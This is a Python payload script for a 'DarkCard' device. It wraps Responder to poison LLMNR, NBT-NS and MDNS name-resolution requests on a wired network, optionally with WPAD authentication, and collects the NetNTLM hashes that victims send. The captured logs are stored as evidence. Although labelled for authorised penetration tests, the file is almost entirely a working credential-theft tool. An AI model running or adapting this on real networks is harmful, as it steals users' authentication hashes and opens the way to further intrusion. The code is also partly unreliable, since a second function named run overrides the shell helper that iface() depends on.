#!/usr/bin/env python3
"""Responder-style NetNTLM capture over a wired segment.

Poison LLMNR, NBT-NS and MDNS name-resolution requests so clients authenticate
to the card and reveal NetNTLM hashes. Only stdlib and the on-device Responder
package are used. No interface configuration is changed; stopping the payload
terminates the Responder process group and copies its logs into the active case
(or the DarkCard Ethernet data area when no case is open).

Authorised penetration tests only.
"""

import datetime
import json
import os
import re
import shutil
import signal
import time
from pathlib import Path

TITLE = "NTLM Capture"
VERSION = "1.0.0"

DATA = Path(os.environ.get(
    "DARKCARD_DATA", str(Path.home() / ".local/share/darkcard")))
LOCAL = DATA / "ethernet" / "eth-ntlm-capture"
RESPONDER_LOGS = Path("/usr/share/responder/logs")

IFACE_RE = re.compile(r"^[A-Za-z0-9_.:@-]+$")
HASH_RE = re.compile(r"NTLMv[12]|NTLMSSP", re.IGNORECASE)

LIVE = {"pid": 0, "iface": "", "mode": "POISON", "log": ""}


# -- helpers ----------------------------------------------------------------

def quote(value: object) -> str:
    text = str(value)
    return "'" + text.replace("'", "'\\''") + "'"


def run(command: str, seconds: int = 15) -> str:
    """Run a bounded shell command and return its combined output."""
    try:
        return os.popen(f"timeout {seconds} {command} 2>&1").read()
    except OSError:
        return ""


def stamp() -> str:
    return datetime.datetime.now().strftime("%Y%m%dT%H%M%S")


def ensure_dir() -> None:
    LOCAL.mkdir(parents=True, exist_ok=True)


def iface() -> str:
    out = run("ip -br link show", 8)
    for line in out.splitlines():
        name = line.split()[0] if line.split() else ""
        if name.startswith(("eth", "en")) and IFACE_RE.match(name):
            return name
    return "eth0"


def start_process(script: str, log: Path, pidfile: Path) -> int:
    """Start a command in its own session; return its pid, or 0 on failure."""
    ensure_dir()
    try:
        pidfile.unlink(missing_ok=True)
    except OSError:
        pass
    inner = f"echo $$ > {quote(pidfile)}; exec {script}"
    os.popen(f"setsid sh -c {quote(inner)} >> {quote(log)} 2>&1 &").read()
    for _ in range(30):
        try:
            pid = int(pidfile.read_text().strip())
            if pid > 1:
                return pid
        except (OSError, ValueError):
            pass
        time.sleep(0.1)
    return 0


def stop_process(pid: int) -> None:
    if pid <= 1:
        return
    try:
        os.killpg(pid, signal.SIGTERM)
    except OSError:
        try:
            os.kill(pid, signal.SIGTERM)
        except OSError:
            pass
    for _ in range(20):
        try:
            os.killpg(pid, 0)
        except OSError:
            return
        time.sleep(0.1)
    try:
        os.killpg(pid, signal.SIGKILL)
    except OSError:
        pass


def evidence_dir() -> Path:
    """Prefer the active case evidence folder; fall back to DarkCard data."""
    try:
        import case
        if case.active():
            target = case.path("evidence")
            target.mkdir(parents=True, exist_ok=True)
            return target
    except (ImportError, RuntimeError, OSError, AttributeError):
        pass
    target = LOCAL / "evidence"
    target.mkdir(parents=True, exist_ok=True)
    return target


def record_evidence(path: Path, kind: str = "capture") -> None:
    try:
        import case
        if case.active():
            case.record(kind, path, {"tool": TITLE, "time": stamp()})
    except (ImportError, RuntimeError, OSError, ValueError, TypeError,
            AttributeError):
        pass


def copy_responder_logs(dest: Path, session: str) -> tuple[int, list[str]]:
    copied: list[str] = []
    total = 0
    if not RESPONDER_LOGS.is_dir():
        return total, copied
    for item in sorted(RESPONDER_LOGS.iterdir()):
        if not item.is_file():
            continue
        keep = ("Client" in item.name or "SessionLog" in item.name or
                "PoisonersLog" in item.name or "Clear-Text" in item.name)
        if not keep:
            continue
        try:
            text = item.read_text(encoding="utf-8", errors="replace")
            total += len(HASH_RE.findall(text))
            target = dest / f"ntlm-{session}-{item.name}"
            target.write_text(text, encoding="utf-8")
            record_evidence(target)
            copied.append(target.name)
        except OSError:
            continue
    return total, copied


def save_evidence(api, log: Path, started: float) -> None:
    dest = evidence_dir()
    session = stamp()
    try:
        output = log.read_text(encoding="utf-8", errors="replace")
    except OSError:
        output = ""
    total, copied = copy_responder_logs(dest, session)
    summary = {
        "tool": "eth-ntlm-capture",
        "title": TITLE,
        "time": datetime.datetime.now().isoformat(timespec="seconds"),
        "interface": LIVE["iface"],
        "mode": LIVE["mode"],
        "duration_seconds": round(time.monotonic() - started, 1),
        "hash_lines": total,
        "console_log": log.name,
        "responder_logs": copied,
        "evidence_dir": str(dest),
    }
    path = dest / f"ntlm-{session}-summary.json"
    try:
        path.write_text(json.dumps(summary, indent=2) + "\n", encoding="utf-8")
        record_evidence(path, "summary")
    except OSError:
        pass
    api.message([f"HASH LINES {total}", f"FILES {len(copied) + 1}",
                 f"SAVED {dest.name}"], 6)


def live_lines(started: float, log: Path) -> list[str]:
    size = 0
    try:
        size = log.stat().st_size
    except OSError:
        pass
    return [
        f"RUNNING {int(time.monotonic() - started)}s",
        f"IFACE {LIVE['iface']}  {LIVE['mode']}",
        "LLMNR NBT-NS MDNS",
        f"LOG {log.name[:22]} {size}B",
        "ESC STOP + SAVE EVIDENCE",
    ]


# -- payload ----------------------------------------------------------------

def run(api) -> None:
    """Configure, confirm, run until Esc, then restore state and save."""
    api.screen(TITLE, [
        "AUTHORISED PENTEST ONLY",
        "LLMNR / NBT-NS / MDNS poison",
        "Captures NetNTLM hashes",
        "Runs until ESC",
        "",
        "OK CONFIGURE   ESC BACK",
    ], "RESPONDER / WIRED")
    if api.read_key(0.15) != "ok":
        return

    name = iface()
    mode = 0
    while True:
        api.screen(TITLE, [
            f"IFACE  {name}",
            f"MODE   {('POISON', 'WPAD AUTH')[mode]}",
            "LLMNR NBT-NS MDNS",
            "1 MODE   OK START",
            "ESC BACK",
        ], "EXPLICIT START REQUIRED")
        key = api.read_key(0.15)
        if key in ("esc", "bs", "z", "h"):
            return
        if key == "1":
            mode = 1 - mode
            continue
        if key == "ok":
            break

    ensure_dir()
    session = stamp()
    log = LOCAL / f"responder-{session}.log"
    pidfile = LOCAL / "responder.pid"
    flags = f"-I {quote(name)}" + (" -wFv" if mode else " -v")
    pid = start_process("sudo -n responder " + flags, log, pidfile)
    if not pid:
        api.message(["RESPONDER START FAILED", f"CHECK {log.name}"], 6)
        return
    LIVE.update(pid=pid, iface=name, mode="WPAD AUTH" if mode else "POISON",
                log=str(log))
    started = time.monotonic()
    try:
        while True:
            api.screen(TITLE, live_lines(started, log), "ESC STOP + SAVE")
            if api.read_key(0.15) in ("esc", "bs", "z", "h"):
                break
    finally:
        stop_process(pid)
        LIVE["pid"] = 0
    save_evidence(api, log, started)
